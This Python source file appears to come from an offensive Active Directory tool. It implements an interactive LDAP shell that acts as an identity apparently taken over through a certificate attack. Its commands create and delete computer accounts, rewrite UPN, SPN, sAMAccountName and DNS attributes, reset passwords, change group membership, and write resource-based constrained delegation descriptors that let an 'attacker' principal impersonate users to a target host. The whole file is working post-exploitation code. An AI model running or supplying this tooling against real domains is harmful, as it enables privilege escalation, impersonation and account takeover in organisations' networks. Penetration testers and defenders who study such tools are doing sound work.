from __future__ import annotations

import re
import secrets
import shlex
from collections.abc import Callable
from typing import Any, ClassVar

from impacket.ldap import ldaptypes
from ldap3 import BASE, MODIFY_ADD, MODIFY_DELETE, MODIFY_REPLACE, SUBTREE
from ldap3.core.exceptions import LDAPException, LDAPInvalidDnError
from ldap3.utils.conv import escape_filter_chars
from ldap3.utils.dn import parse_dn

from ce2t.enumeration.normalization import dns_name_from_dn
from ce2t.models.constants import SE_DACL_PRESENT, SE_SELF_RELATIVE

# Full control for the principal that may act on behalf of the target (as ntlmrelayx writes it).
RBCD_MASK = 0x000F01FF
RBCD_ATTRIBUTE = "msDS-AllowedToActOnBehalfOfOtherIdentity"
# BUILTIN\Administrators, the owner ntlmrelayx/Impacket place on the RBCD descriptor.
RBCD_OWNER_SID = "S-1-5-32-544"
COMPUTERS_CONTAINER_GUID = "AA312825768811D1ADED00C04FD8D5CD"
# userAccountControl SERVER_TRUST_ACCOUNT: the account of a domain controller.
SERVER_TRUST_ACCOUNT = 0x2000


class ShellError(Exception):
    """A command could not be carried out; its message is safe to show the operator."""


class LdapShell:
    """A restricted LDAP shell over a bound connection, acting as the mapped identity.

    Writes go straight to the directory as that identity; text setters print the attribute's
    previous value. RBCD creation refuses an existing descriptor. Nothing is journalled: it acts
    as the certificate's victim, which is not the identity exploit/rollback would replay as.
    """

    # verb -> (method, argument count or the accepted counts, usage line)
    COMMANDS: ClassVar[dict[str, tuple[str, int | tuple[int, ...], str]]] = {
        "add_pc": ("add_pc", (1, 2), "add_pc <computer-name> [container-dn]"),
        "del_pc": ("del_pc", 1, "del_pc <computer>"),
        "set_upn": ("set_upn", 2, "set_upn <target> <upn>"),
        "set_spn": ("set_spn", 2, "set_spn <target> <spn>"),
        "set_samaccountname": ("set_samaccountname", 2, "set_samaccountname <target> <name>"),
        "set_dns": ("set_dns", 2, "set_dns <target> <dnsHostName>"),
        "set_rbcd": ("set_rbcd", 2, "set_rbcd <target-computer> <attacker>"),
        "clear_rbcd": ("clear_rbcd", 1, "clear_rbcd <target-computer>"),
        "change_password": ("change_password", 2, "change_password <target> <new-password>"),
        "add_to_group": ("add_to_group", 2, "add_to_group <member> <group>"),
        "del_from_group": ("del_from_group", 2, "del_from_group <member> <group>"),
        "help": ("help", 0, "help"),
    }

    def __init__(self, connection: Any, base_dn: str, identity: str) -> None:
        self._conn = connection
        self._base = base_dn
        self._identity = identity
        self._writes = 0

    def run(
        self, read_line: Callable[[str], str], write_line: Callable[[str], None]
    ) -> int:
        """Loop until exit or end of input; return the number of changes written."""
        write_line(self._banner())
        while True:
            try:
                raw = read_line("ldap> ")
            except (EOFError, KeyboardInterrupt):
                break
            line = raw.strip()
            if not line:
                continue
            if line.split()[0].casefold() in ("exit", "quit"):
                break
            write_line(self.execute(line))
        return self._writes

    def execute(self, line: str) -> str:
        """Parse and run one command line, returning the text to show."""
        try:
            parts = shlex.split(line)
        except ValueError as exc:
            return f"[!] {exc}"
        if not parts:
            return ""
        entry = self.COMMANDS.get(parts[0].casefold())
        if entry is None:
            return f"Unknown command '{parts[0]}'. Type 'help'."
        method, argc, usage = entry
        args = parts[1:]
        if len(args) not in (argc if isinstance(argc, tuple) else (argc,)):
            return f"Usage: {usage}"
        handler: Callable[..., str] = getattr(self, method)
        try:
            return handler(*args)
        except ShellError as exc:
            return f"[!] {exc}"

    # -- commands -----------------------------------------------------------------

    def help(self) -> str:
        return "Commands:\n" + "\n".join(
            f"  {usage}" for _, _, usage in self.COMMANDS.values()
        )

    def set_upn(self, target: str, value: str) -> str:
        return self._replace(target, "userPrincipalName", value)

    def add_pc(self, name: str, container: str = "") -> str:
        hostname = name.removesuffix("$")
        if not re.fullmatch(r"[A-Za-z0-9](?:[A-Za-z0-9-]{0,13}[A-Za-z0-9])?", hostname):
            raise ShellError(
                "Use a computer name of 1-15 letters/digits/hyphens, optionally ending $"
            )
        if hostname.isdigit():
            raise ShellError("The computer name cannot consist entirely of digits")
        if not (self._conn.server.ssl or self._conn.tls_started):
            raise ShellError("add_pc requires LDAPS or StartTLS")
        domain = dns_name_from_dn(self._base)
        if not domain:
            raise ShellError("The directory naming context does not identify an AD domain")
        if container:
            try:
                parse_dn(container)
            except LDAPInvalidDnError:
                raise ShellError(f"{container} is not a distinguished name") from None
        else:
            entries = self._search(
                f"<WKGUID={COMPUTERS_CONTAINER_GUID},{self._base}>", "(objectClass=*)", [], BASE
            )
            if len(entries) != 1:
                raise ShellError("Could not resolve the domain's default computers container")
            container = entries[0]["dn"]
        dn = f"CN={hostname},{container}"
        account = hostname + "$"
        fqdn = f"{hostname}.{domain}"
        # 192 random bits plus representatives of all four password complexity categories.
        password = secrets.token_urlsafe(24) + "aA1!"
        attributes = {
            "sAMAccountName": account,
            "dNSHostName": fqdn,
            "userAccountControl": 4096,  # WORKSTATION_TRUST_ACCOUNT
            "servicePrincipalName": [
                f"HOST/{hostname}", f"HOST/{fqdn}",
                f"RestrictedKrbHost/{hostname}", f"RestrictedKrbHost/{fqdn}",
            ],
            "unicodePwd": f'"{password}"'.encode("utf-16-le"),
        }
        try:
            added = self._conn.add(
                dn, ["top", "person", "organizationalPerson", "user", "computer"], attributes
            )
        except (LDAPException, OSError, KeyboardInterrupt) as exc:
            # The DC may have committed the Add. Retain the intended credentials for recovery.
            return (
                f"[!] LDAP add outcome is unknown ({type(exc).__name__}) for {dn}; "
                "inspect the directory before retrying.\n"
                f"Unconfirmed account: {account}\nGenerated password: {password}"
            )
        if not added:
            if (self._conn.result or {}).get("description") == "insufficientAccessRights":
                raise ShellError(
                    f"Computer creation failed: insufficientAccessRights for {self._identity} "
                    f"at {dn}. Check computer-creation permissions on the container and "
                    "the domain's machine-account quota."
                )
            raise ShellError(f"Computer creation failed: {self._result()}")
        self._writes += 1
        return f"Created computer {account} at {dn}\nGenerated password: {password}"

    def del_pc(self, target: str) -> str:
        if not target.endswith("$") and not ("," in target and "=" in target):
            target += "$"
        dn, raw = self._resolve(target, "objectClass", "userAccountControl")
        if b"computer" not in (value.lower() for value in raw.get("objectClass", [])):
            raise ShellError(f"{dn} is not a computer account; refusing to delete it")
        control = _text(raw.get("userAccountControl"))
        if not control.isdecimal() or int(control) & SERVER_TRUST_ACCOUNT:
            raise ShellError(f"{dn} is a domain controller or unreadable; refusing to delete it")
        try:
            deleted = self._conn.delete(dn)
        except (LDAPException, OSError) as exc:
            raise ShellError(
                f"LDAP delete outcome is unknown ({type(exc).__name__}) for {dn}; "
                "inspect the directory before retrying"
            ) from None
        if not deleted:
            raise ShellError(f"Computer deletion failed: {self._result()}")
        self._writes += 1
        return f"Deleted computer {dn}"

    def set_spn(self, target: str, value: str) -> str:
        return self._replace(target, "servicePrincipalName", value)

    def set_samaccountname(self, target: str, value: str) -> str:
        return self._replace(target, "sAMAccountName", value)

    def set_dns(self, target: str, value: str) -> str:
        return self._replace(target, "dNSHostName", value)

    def change_password(self, target: str, password: str) -> str:
        dn, _ = self._resolve(target)
        encoded = f'"{password}"'.encode("utf-16-le")
        self._modify(dn, {"unicodePwd": [(MODIFY_REPLACE, [encoded])]})
        return f"password reset on {dn}"

    def set_rbcd(self, target: str, attacker: str) -> str:
        dn, raw = self._resolve(target, RBCD_ATTRIBUTE)
        if raw.get(RBCD_ATTRIBUTE):
            raise ShellError(f"{RBCD_ATTRIBUTE} on {dn} is already present; refusing to overwrite")
        attacker_sid = self._object_sid(attacker)
        descriptor = _rbcd_descriptor(attacker_sid)
        # This attribute is single-valued: ADD also refuses a concurrent creation on the DC.
        self._modify(dn, {RBCD_ATTRIBUTE: [(MODIFY_ADD, [descriptor])]})
        return (
            f"{RBCD_ATTRIBUTE} on {dn}: absent -> {attacker} ({attacker_sid}) "
            "may now impersonate to it"
        )

    def clear_rbcd(self, target: str) -> str:
        dn, raw = self._resolve(target, RBCD_ATTRIBUTE)
        if not raw.get(RBCD_ATTRIBUTE):
            return f"{RBCD_ATTRIBUTE} on {dn} is already absent"
        previous = raw[RBCD_ATTRIBUTE]
        # Delete the observed value only, so a concurrent replacement is preserved.
        self._modify(dn, {RBCD_ATTRIBUTE: [(MODIFY_DELETE, previous)]})
        return f"{RBCD_ATTRIBUTE} on {dn} cleared; previous descriptor (hex): {previous[0].hex()}"

    def add_to_group(self, member: str, group: str) -> str:
        member_dn, _ = self._resolve(member)
        group_dn, _ = self._resolve(group)
        self._modify(group_dn, {"member": [(MODIFY_ADD, [member_dn])]})
        return f"{member_dn} added to {group_dn}"

    def del_from_group(self, member: str, group: str) -> str:
        member_dn, _ = self._resolve(member)
        group_dn, _ = self._resolve(group)
        self._modify(group_dn, {"member": [(MODIFY_DELETE, [member_dn])]})
        return f"{member_dn} removed from {group_dn}"

    # -- helpers ------------------------------------------------------------------

    def _replace(self, target: str, attribute: str, value: str) -> str:
        dn, raw = self._resolve(target, attribute)
        before = _text(raw.get(attribute))
        self._modify(dn, {attribute: [(MODIFY_REPLACE, [value])]})
        return f"{attribute} on {dn}: {before} -> {value}"

    def _resolve(self, name: str, *attributes: str) -> tuple[str, dict[str, list[bytes]]]:
        """Resolve a sAMAccountName (or a distinguished name) to one object."""
        value = escape_filter_chars(name)
        if "," in name and "=" in name:
            query = f"(distinguishedName={value})"
        else:
            query = f"(sAMAccountName={value})"
        entries = self._search(self._base, query, list(attributes))
        if not entries:
            raise ShellError(f"no object matches {name}")
        if len(entries) > 1:
            raise ShellError(f"{name} matched {len(entries)} objects; use a distinguished name")
        return entries[0]["dn"], entries[0].get("raw_attributes", {})

    def _search(
        self, base: str, query: str, attributes: list[str], scope: str = SUBTREE,
    ) -> list[dict[str, Any]]:
        try:
            self._conn.search(base, query, search_scope=scope, attributes=attributes or None)
        except (LDAPException, OSError) as exc:
            raise ShellError(f"LDAP search failed ({type(exc).__name__})") from None
        # ldap3 returns False for a successful search with no entries as well as for errors.
        if (self._conn.result or {}).get("result") != 0:
            raise ShellError(f"LDAP search failed: {self._result()}")
        return [
            item
            for item in (self._conn.response or [])
            if item.get("dn") and item.get("type", "searchResEntry") == "searchResEntry"
        ]

    def _object_sid(self, name: str) -> str:
        _, raw = self._resolve(name, "objectSid")
        data = raw.get("objectSid")
        if not data:
            raise ShellError(f"{name} has no objectSid")
        return str(ldaptypes.LDAP_SID(data=data[0]).formatCanonical())

    def _modify(self, dn: str, changes: dict[str, list[tuple[str, list[Any]]]]) -> None:
        try:
            modified = self._conn.modify(dn, changes)
        except (LDAPException, OSError) as exc:
            raise ShellError(
                f"LDAP write outcome is unknown ({type(exc).__name__}); "
                "inspect the directory state before retrying"
            ) from None
        if not modified:
            raise ShellError(self._result())
        self._writes += 1

    def _result(self) -> str:
        result = getattr(self._conn, "result", None) or {}
        return str(result.get("description") or "unknown error")

    def _banner(self) -> str:
        return (
            f"LDAP shell as {self._identity} on {self._base}. "
            "Type 'help' for commands, 'exit' to leave."
        )


def _text(values: list[bytes] | None) -> str:
    if not values:
        return "<absent>"
    return ", ".join(value.decode("utf-8", "replace") for value in values)


def _rbcd_descriptor(sid: str) -> bytes:
    """A self-relative descriptor whose DACL lets `sid` act on behalf of the target."""
    descriptor = ldaptypes.SR_SECURITY_DESCRIPTOR()
    descriptor["Revision"] = b"\x01"
    descriptor["Sbz1"] = b"\x00"
    descriptor["Control"] = SE_SELF_RELATIVE | SE_DACL_PRESENT
    descriptor["OwnerSid"] = ldaptypes.LDAP_SID()
    descriptor["OwnerSid"].fromCanonical(RBCD_OWNER_SID)
    descriptor["GroupSid"] = b""
    descriptor["Sacl"] = b""
    acl = ldaptypes.ACL()
    acl["AclRevision"] = 4
    acl["Sbz1"] = 0
    acl["Sbz2"] = 0
    acl.aces = [_allow_ace(sid, RBCD_MASK)]
    descriptor["Dacl"] = acl
    return bytes(descriptor.getData())


def _allow_ace(sid: str, mask: int) -> ldaptypes.ACE:
    ace = ldaptypes.ACE()
    ace["AceType"] = ldaptypes.ACCESS_ALLOWED_ACE.ACE_TYPE
    ace["AceFlags"] = 0
    body = ldaptypes.ACCESS_ALLOWED_ACE()
    body["Mask"] = ldaptypes.ACCESS_MASK()
    body["Mask"]["Mask"] = mask
    body["Sid"] = ldaptypes.LDAP_SID()
    body["Sid"].fromCanonical(sid)
    ace["Ace"] = body
    return ace
